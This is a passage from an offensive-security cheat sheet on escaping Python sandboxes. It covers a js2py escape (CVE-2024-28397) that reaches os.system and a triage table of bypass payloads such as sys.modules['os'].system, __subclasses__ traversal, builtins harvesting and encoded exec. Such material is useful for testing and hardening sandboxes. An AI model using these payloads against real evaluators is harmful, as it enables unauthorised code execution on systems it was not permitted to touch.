```

3. Related bypass: `python -O` also removes `assert` in the form `assert x, "msg"`; any authorization logic relying on assertion failure raises is skipped.

## Js2py Sandbox Escape (CVE-2024-28397)

**When to use:** The target evaluates untrusted JavaScript through `js2py` in a Python process.

**Preconditions:** Unpatched `js2py` (<= 0.74) with the vulnerable `__js_eval__`/attribute-lookup path reachable. Confirm the installed version first.

1. Determine the js2py version in the target environment.
2. If it matches the vulnerable range, use the public CVE-2024-28397 Python-side payload to reach `os.system` through js2py's JS-to-Python object bridge.
3. Verify the installed package is patched (`pip show js2py`) before relying on the escape; upgrading to a fixed release removes the primitive.

## Operator Triage Table

| Obstacle | Technique | Reference payload |
|---|---|---|
| No `os`/`subprocess` imported | Borrow module object from loaded subclasses | `sys.modules["os"].system("ls")` |
| `__builtins__` stripped | Harvest from function/class globals | `help.__call__.__builtins__` |
| `__class__`/`__base__` filtered | Use `__mro__`, `__getattribute__`, `__bases__` | `"".__class__.__mro__[1].__subclasses__()` |
| Calls forbidden | Decorators, operator overloads, metaclass `__getitem__`, exception raise | `@exec @input` |
| `;`/newline filtered | `compile(..., ' ', 'exec')`, walrus, encoding | octal/hex/base64 `exec` |
| `(` filtered in format strings | `[]` indexing into `__getitem__` gadget | `cdll[/path/to/file]` |
| Assertions stripped | Confirm `__debug__` is False | `python3 -c 'print(__debug__)'` |
| Only expression evaluation | `str()` probe, then attribute traversal | `+str(True)+` |
